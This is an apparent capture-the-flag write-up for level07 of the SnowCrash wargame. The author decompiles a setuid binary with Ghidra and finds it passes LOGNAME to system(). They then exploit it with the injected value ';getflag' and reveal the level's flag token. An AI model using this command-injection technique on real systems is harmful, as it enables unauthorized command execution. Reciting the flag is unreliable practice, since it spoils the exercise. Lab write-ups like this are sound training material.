__
First thing we have a `level07` binary in the home directory
we run 
```
level07@SnowCrash:~$ find / -user level07 2>/dev/null | grep -v proc
/dev/pts/0
level07@SnowCrash:/dev/pts$ file 0
0: character special
```
No clues at the moment except the fact that we have a binary and a special character wich we have permissions to
__
The 0 doesn't represent anything, but after decompiling and running ghidra to get the source code of the binary
```
┌──(kali㉿kali)-[~/42/SnowCrash/level07]
└─$ scp -P 4242 level07@192.168.118.148:/home/user/level07/level07 .
```
![[Pasted image 20240812095352.png]]
we found out that the program will take the enviorment variable LOGNAME, transforms it in a string and execute it as system.
__
```
level07@SnowCrash:~$ export LOGNAME=\;getflag
level07@SnowCrash:~$ ./level07 

Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
```